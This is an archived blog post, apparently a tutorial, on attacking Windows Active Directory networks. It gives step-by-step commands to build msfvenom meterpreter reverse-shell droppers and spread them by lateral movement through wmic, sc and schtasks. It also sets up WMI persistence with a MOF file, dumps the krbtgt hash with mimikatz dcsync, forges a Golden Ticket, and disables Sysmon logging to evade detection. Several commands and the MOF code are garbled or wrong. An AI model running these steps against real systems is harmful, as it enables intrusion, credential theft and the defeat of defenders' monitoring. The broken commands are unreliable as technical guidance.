# Red Team Concepts by Mr. David

- **Source URL:** https://medium.com/@darshannnaik1234/red-team-concepts-by-mr-david-5650776fd778?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250822020325/https://medium.com/@darshannnaik1234/red-team-concepts-by-mr-david-5650776fd778
- **Fetched:** 2026-12-21
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9614 (id 9614)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Red Team Concepts by Mr. David

Hey my dear ethical hackers and security researcher kiddos. Your friend a Security Researcher **Mr. David aka darshanhackz** is back with another interesting topic that is Reeeedddddd Teeeam Yooo looks kinda interesting yeah but little bit tough to understand. Now the question is it really that much tough… the answer is NOOOO Mr. David is here so you don’t need to worry about anything I will make the each concept very easy and in a funny way so you can understand it in a better way. Let just started.

Those who think a pentesting is a part of the red teaming then I wanna tell them sorry my kiddo there is a lot of difference in between the **Red Teaming and Penetration** Testing both of them. See the thing is in the Penetration Testing you are having the particular scope of the target and you were having a limited validation and there we deal with the vulnerabilities mostly and report them to resolve. Red Team is more different then pentesting here we need to take the advantage of the vulnerabilities and exploit the system with payload then here we have to go with further exploitation where we need to do lateral movement from one system to other system and all the system can able to extract all the information within the network device. Here main target of the user to gain the administrator.

**Red team also have same kind of methodology to takeover target just like a pentest but here there is different**

- Recon
- Scanning and Enumeration
- Initial Access
- Lateral Movements
- Exploitation
- Reporting

**In the Red Team we must understand the three base concept i.e., :**

- IT Infra.
- TTP’s ( Tactics , Techniques , Procedures).
- Adversary.

This are nothing but some understanding of the structure of the Infra , AD , Network of the organization. We can use the scanning and recon to get and capture the information of the target so that we can meet the tactics criteria.

Before going to into the red team lets understand first about the AD DS means Active Directory. See within the organization there is computerize user management system. That can be achievable with AD. AD DS is a directory service from microsoft used to mange users, computers and other resources in the network. Think of it like the central brain of windows network cause it stores information and manage authentication as well authorization of the user.

# **Key Concepts in AD DS :**

- **Domain :** A domain is like a security boundary that contains objects like users, computers, and groups.
→ Ex. david.com
- **Domain Controller (DC):** it is a server that runs AD DS and responds to security authentication request.
- **Forest :** Topmost level of the AD DS structure. It can contain multiple domains that trust each other.
- **Tree :** it is a collection of one or more domains that share a contiguous namespace.
→ corp.david.com
→ sales.corp.david.com
- **Objects :** Every element in AD (users , groups , printer, etc.,). Each object has a Globally Unique Identifier (GUID) and a Distinguished Name.

In the Red Team we need to understand the WMI too. So what is WMI. WMI is a Windows Management Instrumentation , it helps us to manage to windows environment operations and device both locally and remotely. So here we can able to do the management with local way and remote way to means we can able to do the lateral movement very easily with this service. This is very helpful for the Post Exploitation & later phases. Here we can use Schtask ( Manage Scheduled Task) & SCM ( Service Control Manager).

Okay so as per the concept we are also going to see above in detail but here I will not explain that much creator of the dropper payloads and recon scan we will mostly discuss the main post exploitation method.

# **Tools those are mostly use :**

- **Powersploit :** Suite of powershell modules for all phases of pentesting.
- **Bloodhound :** Windows Domain AD Virtualization.
- **Mimikatz :** Hash dumping , kerberost , Pass the hash , Build Golden Ticket.
- **Impacket :** Collcetion of different protocol , remote execution , kerberos , credential extraction.

Before going into the Actual Hacking let us learn some of the commands those will be helpful for the Windows Internals for the AD.

To understand the structure of the network we need to use the netstat.

`C:\windows\system> netstat -tulp #### For Network Static``C:\windows\system> hostname ### Host name information``C:\windows\system> route ### will give you the routing traffic` `C:\windows\system> ping ### ICMP Packet path to check host is up or not.``C:\windows\system> arp -a`  Now let us understand some Windows Mangement.

It will give you all information about the domain.

 `C:\windows\system> net user <Domain Name> /domain` `C:\windows\system> net group /domain`  `C:\windows\system> net user /domain` `C:\windows\system> net group /domain "domain admins"`
Now we we will make any user to admin.

`C:\windows\system> net group "Domain admin" "<user_from_ad>" /add /domain`
Now let us check that with the below command that the user is admin or not for our confirmation.

`C:\windows\system> net user <user> /domain`
Now we want to remove the permission or the role of the admin with below command.

 `C:\windows\system> net group "Domain Admin" <name> /admin /delete`
How to make a user active :

`C:\windows\system> net user <user_name> /active:yes /domain`
Now we will use the wmic means windows management integration command. 

For listing of the user :

`C:\windows\system> wmic group list brief` **Lets us do some Domain Enumeration with some commands.**

Here we will use the Cobalt Strike C2 server for understanding the enumeration of the AD. You can also use the metasploits meterpreter session you can take that as a C2 Server. Now let us begin.


```
First we will get the domain information by below command. 
Becon > powershell get-netdomain 
Domain Controller information 
Becon > powershell get-netdomaincontroller 
Domain company Policy
Becon > powershell get-netdomainpolicy 
Domain Computers
Becon > powershell get-netcomputer
Now check loggin details 
Becon > powershell get-netcomputer | get-netloggon
Check futher detailes of the computer names. 
Becon > powershell get-netloggon  - ComputerName "<Computer Name>"
```
Now suppose you have the meterpreter connection so here we will use the wmic commands for the enumeration.

We need to extract the domain controller name and address.

`C:\windows\system> wmic netdomain get domaincontrolleraddress , domainname`
Now extract the system information about the target.

```
 C:\windows\system> systeminfo 
 C:\windows\system> net localgroup administrator
```
Let us fetch all the running services

`C:\windows\system> wmic service where state=''running'' get caption, name , statemode , state`
Now check out all the processes running in the background.

 `C:\windows\system> netstat -anob`
If you find any process then lets check about any process with wmic.

`C:\windows\system> wmic process where name="<Process_Name>" get name , processid , executablepath````
Search for the specific file : 
 C:\windows\system> dir /r *"Filename"*
Search for the hidden file : 
 C:\windows\system> dir /A:H /s *File*
```
# **Initial Access and Exploitation :**

So this are above the basic command those will be required to delve into the Red Team AD Exploitation. Now here rather then the stageless payload we are using the staged payload. Now you will be confuse here what is this staged and stageless.

- **Stageless payload** you can directly able to make the reverse connection to the attacker control so here we just need a CVE or the already present vulnerability to takeover the target.
- **Staged Payload** means where we can create or craft the exploit or with the help of any exploit creation tool then we will execute the exploit into the system of the victim user. In this condition before that exploit execute we need to sent it or drop it into the victim computer so here we are naming that staged payload as a dropper. We have to drop this payload within the victim user via any method. You can send over the python http server or apache server or can send over the temp mail , it depends on you how to send the file.

So first we need to create the staged payload cause definitely the windows server where the AD is running will not having any old vulnerabilities or any CVEs so with the help of the metasploit we are going to create the easy Command and Control server of the attacker as well as we are going to create the malicious executable that will run into the victims environment.


Now for the creation of the payload we will use here msfvenom.

`msfvenom -p windows/meterpreter/reverse_tcp LHOST=<your_ip> LPORT=<your_port> -f exe -o test.exe`
After entering the detail it will create the test.exe that we are going to drop and test into our environment of the victim. Then we will start the msfconsole with the same command : msfconsole

```
Now into the msf setting : 
msf > use exploit/multi/handler
msf > set payload windows/meterpreter/reverse_tcp
msf > set LHOST <your_ip>
msf > set LPORT <your_port>
msf > run
```
Our metasploit C2 server is started , now just need to drop the file. You can use here apache or $ python http.server -m 80 into your linux machine.

After executing the file you will get the meterpreter connection. Now lets just explore.

```
meterpreter > getuid        ## this will give you the details of the server and IDs running on that DC. 
meterpreter > download <filename>      ## you can download any file from the victim PC. 
meterpreter > lpwd   ## this will give your local working directory
meterpreter > lls  ## this will give you local machine path
meterpreter > upload <impacket-payloads> 
```
Before inserting the payloads you can also check the payload in the kali via another console check out the various payloads from the impackets.

Now we were executed our file that is helping us to run and there is one more process within the windows server that is executing in the backend for recording the logs. Now here we have to kill those tasks.

First get into the shell mode.

`meterpreter > shell````
C:\windows\system> tasklist
C:\windows\system> tasklist ls <id> 
C:\windows\system> ## Identify the process id for the process event of sysmon and any process that is helping to user to send logs in the system
C:\windows\system> tasklist ls <attacking_IP> /<id> 
```
**Post Exploitation :**

Now we will explore the local process. This is the main part of the Red Teaming from this step the pivoting of system will start in the effecting way. Here we will use the wmic windows management instrumentation to get into the system pivoting. Now let us test we can able to create any process with the help of this pivoting technique. Here we will create the calculator process for testing purpose , if you are using the created labs then definitely this will help you to clearly see the what are you activating and which exe you have executed. Now put down the below command.

```
C:\windows\system> wmic /node:<vitctim_IP> process call create "C:\windows\system32\calc.exe 
We have dropper test.exe now we will try to send the same exe execution to the victim IP by just using sc (service use for management) 
C:\windows\system>  sc \\ <victim IP > query test start
Execution of the test.exe we have to stop then. 
C:\windows\system>  sc \\ <victim_IP> delete test
```
**Lateral Movement with WMIC**

Let us start the new section that is Lateral Movement. Already we are having the session of the meterpreter with the one IP of the victim. Now lets us explore the other user IP’s and do some lateral movement.

```
meterpreter > getuid 
meterpreter > net user <user> ## if you got the domain admin name via scanning and enumeration put it here , so that it will give you all the user list present in the DC of that AD.
meterpreter > ipconfig
meterpreter > ping <the IP's we got from the net user , to check those users are active or not> 
meterpreter > ## Now we will test the IP's those are responding back with the ping and will list the content from the directory
meterpreter > dir \\ <remote_IP\C$ 
meterpreter > dir ## you will observe that there is our test.exe payload into this system , now we have to send or copy that same exe to the other IP within the system. 
meterpreter > copy test.exe \\ <remote_ip>\C$
meterpreter > ## run the file with same method 
meterpreter > execute \\ <remote_Ip>\C$\test.exe ### this might not run
```
You know how to do the execution or we can do run with the wmic ( windows management instrumentation)

`meterpreter > wmic /node: "IP" process call create " \\ <remote_ip>\C$\test.exe"`
It will give you the process ID , Here you will have another session on the meterpreter.

```
meterpreter > session -I   #### this will give you the session list.
meterpreter > ps ## we will see the process are running in the user. 
```
**Schtasks :** this is the scheduled task process , that will help to scheduled the task in the windows , so with the help of this how can we do the lateral movement for the new IP. First we have to open the meterpreter session that we have created.

```
meterpreter > shell
C:\windows\system> copy test.exe \\ <remote_IP_AD_Victim>\C$ 
C:\windows\system>  schtasks /create /s /p /tn test /sc one /sd <date> /st <time > /ru system /tr "C:\test.exe"
```
This will execute and you will get the session with the help of the schtasks. Means we have successfully created the another shell of new AD member.

Hahaha interesting.

Now here we will use the service list abusement and getting takeover to the AD member haha means lateral movement with the service file.

Let do same thing from start with msfvenom cause heere we are not create the executing thesimple exe file and running here we want to run the svc file into the machine of the victim. Now let us jump into the kali machine.

`#msfvenom -p windows/meterpreter/reverse_tcp LHOST=<your_ip> LPORT=<your_port> -f service -o testsvc.exe`
upload the file to the apache or start any server like python http server to fetch in the takeover machine that we are having into the previous session. Then we will move this file to do the pivoting.

```
meterpreter > shell
C:\windows\system> copy testsvc.exe \\ <victim_member_of_AD> \ C$ 
C:\windows\system> let us check the file is uploaded or not
C:\windows\system> dir \\ <IP> \C$
C:\windows\system> sc \\ IP \\ create test binpath = C:\testsvc.exe 
C:\windows\system> sc \\ IP start testsvc
```
Yuppp takeover is done now.

Now we will create the mof file for takeover the machine to access the server with the Golden Ticketing attack via kerberoasting. MOF file means the Managed Object Format that will help you to use the schemas and upper classes with WMI.

Let us create one .mof file

```
------- 
#pragma namespace (" \\\\ . \\ root \\ subscription ")
Instance of CommandLineEventConsumer as $Cons
{
 Name = " Test Consumer";
 CommandLineTemplate = "C:\\test.exe";
};
Instance of _EventFilter as $Filt 
{
 Name = "TestFilter";
 Query = " Select  * from --InstanceDeletionEvent within 5 " where TargetInstance ISA \|Wind32 _Process\"  "AND TargetInstanceName = \"win32calc.exe" ";
 QueryLanguage = "WQL";
 EventSpace = "root \\ Subscription";
};
Instance of __FilterToConsumerBinding 
{
          Filter = $Filt;
          Consumer = $cons;
};
-----------
```
# **Code Explanation :**

**1. Namespace Declaration**

\`#pragma namespace (“\\\\.\\root\\subscription”)\`

This tells WMI that the objects defined here belong to the \`root\subscription\` namespace, which is where event subscriptions are typically created.

**2. CommandLineEventConsumer**

\`\`\`mof

Instance of CommandLineEventConsumer as $Cons

{

Name = “Test Consumer”;

CommandLineTemplate = “C:\\test.exe”;

};

\`\`\`

This defines a consumer object named “Test Consumer.” A consumer is something that acts when an event happens. Here, the consumer runs the command \`C:\test.exe\` when triggered.

**3. \_EventFilter**

\`\`\`mof

Instance of \_EventFilter as $Filt

{

Name = “TestFilter”;

Query = “Select \* from \_\_InstanceDeletionEvent within 5 where TargetInstance ISA ‘Win32\_Process’ AND TargetInstance.Name = ‘win32calc.exe’”;

QueryLanguage = “WQL”;

EventNamespace = “root\\subscription”;

};

\`\`\`

This defines a filter named “TestFilter” that watches for a specific event. The event is an \`\_\_InstanceDeletionEvent\` (meaning an instance was deleted) that happens within 5 seconds. The filter looks specifically for when a process (\`Win32\_Process\`) named \`win32calc.exe\` (the Calculator) is deleted (i.e., terminated). The query language is WQL, which is like SQL for WMI.

**4. \_\_FilterToConsumerBinding**

\`\`\`mof

Instance of \_\_FilterToConsumerBinding

{

Filter = $Filt;

Consumer = $Cons;

};

\`\`\`

This binds the filter and the consumer together. It means “when the event described by \`$Filt\` happens, trigger the consumer \`$Cons\`.”

**Putting it all together:**

This script sets up a watcher that monitors if the Calculator process (\`win32calc.exe\`) is closed or terminated. When that happens, it automatically runs the program \`C:\test.exe\`.

This is useful for automating actions based on system events, like running cleanup scripts or logging when certain processes stop.

Now we will send this file test.mof to the sessino that we have created and test it for run.

`C:\windows\system> mof comp test.mof` # **Golden Ticket :**

The Golden Ticket attack is a powerful and stealthy attack technique targeting Microsoft Active Directory environments. It exploits the Kerberos authentication protocol by forging a Ticket Granting Ticket (TGT), which is the core ticket used to request access to services within a Windows domain.

Here’s how it works in detail:

An attacker who compromises a domain controller or obtains the domain’s Kerberos Key Distribution Center (KDC) service account’s secret key (the KRBTGT account password hash) can create a forged TGT, called a “Golden Ticket.” This forged ticket is cryptographically valid because it’s signed with the real KRBTGT key, allowing the attacker to impersonate any user, including highly privileged accounts like Domain Admins.

With a Golden Ticket, the attacker can generate valid Kerberos tickets at will, granting unrestricted access to any resource in the domain without needing to authenticate again. This access persists until the KRBTGT password is changed twice (because Windows caches the old keys for a while), making detection and remediation difficult.

Golden Ticket attacks are often used for long-term persistence, lateral movement, and privilege escalation in compromised Active Directory environments.

Golden Ticket Require four things :

1. User
2. Domain
3. Domain Sid
4. Krbtgt hash

Let us jump back to the session we have created on the meterpreter.

Here we will need a mimikatz tool to perform the Golden Ticket attack. So first you can download the mimikatz from the open source web. Now we will upload this to the remote victim IP.

```
meterpreter> upload "Path \ \ \ mimikatz.exe"
meterpreter> shell
C:\windows\system> mimikatz 
C:\windows\system> # dcsync /domain:<name> /user: krbtgt 
```
It will give us sid krbtgt

We will find here Domain Controller & NTLM Hash of the current tgt. Now we will look at the domain admin.

`C:\windows\system> net group "domain admin" /domain` Now access the domain session

```
C:\windows\system> net user "<USER>" /domain 
C:\windows\system> dir \\ [DC NAME] domain controller
C:\windows\system> #### Now we will create the golden ticket. 
C:\windows\system> mimikatz
C:\windows\system> # Kerberos : : golden /domain:[DOMAIN NAME] /sid : [SID] /kebtgt :[HASH] /user:[USER] /ptt. 
```
This will create the golden ticket.

`C:\windows\system> # kerberos: :list` Now let us try to access DC

`C:\windows\system> dir \\ [Domain-Controller]\C$` If you follow the correct method then you will have the access of the Domain Controller directly.

# **Evasion Techniques :**

This is one of the interesting thing here we need to bypass here the rules and monitoring software that are running on the windows, mostly within the Win Server they will prefer the sysmon to store the logs and have the control over the malicious activity. Now we are going to check the activity within the labs how this will work or you can do it directly. Here we conducting the red team operation where this whole operation will remain undetected. We are going to hide the network as well as host activity within the network and at last we are going to clean the tracks.

Blue team use the sysmon runing into the windows internals , in windows even viewer you can clearly able to observe the red team activity is stored into the system of the server.


Let us start with the evasion,

First open and check the session that we are running on the windows environment & confirm which process are running within the windows terminal. Then check for the sysmon process running in the system.

```
C:\windows\system> fltmc    --> Command to get the path where the sysmon is runnning , means nothing but the process in the backend. 
C:\windows\system> wmic process where name="sysmon.exe" get ExecutablePath
C:\windows\system> [path ] -c 
```
First try to check whether the file is executing on which path remains undetected , sometime you send a file to desktop and run from there so it will detect in the sysmon , here we have to check the path where the sysmon is not detecting. Change the path and check it.

```
meterpreter > upload test.exe 
# mv test.exe test.blah    --> we will change the file extension to confuse the sysmon exe. 
meterpreter >  upload test.blah 
meterpreter > mv test.blah test.exe 
meterpreter > execute -f test.exe 
```
Here we will run the file , but the test executed log will trigger. So it is also loading into the win log where we are not able to bypass or evasion. At last we have to remove the sysmon process those who are recording this all logs. Here we are finishing the problem from the root.

`meterpreter > fltmc unload sysmon.exe // path may vary and name too.` That set and the evasion it done

This is all basics and some sort of Red Team writeup from my side. I know this is one of the biggest writeup uptill now. But this would be very worth for you and this will definitely going to help you. This all from my side kiddos.

Thank you for the reading.
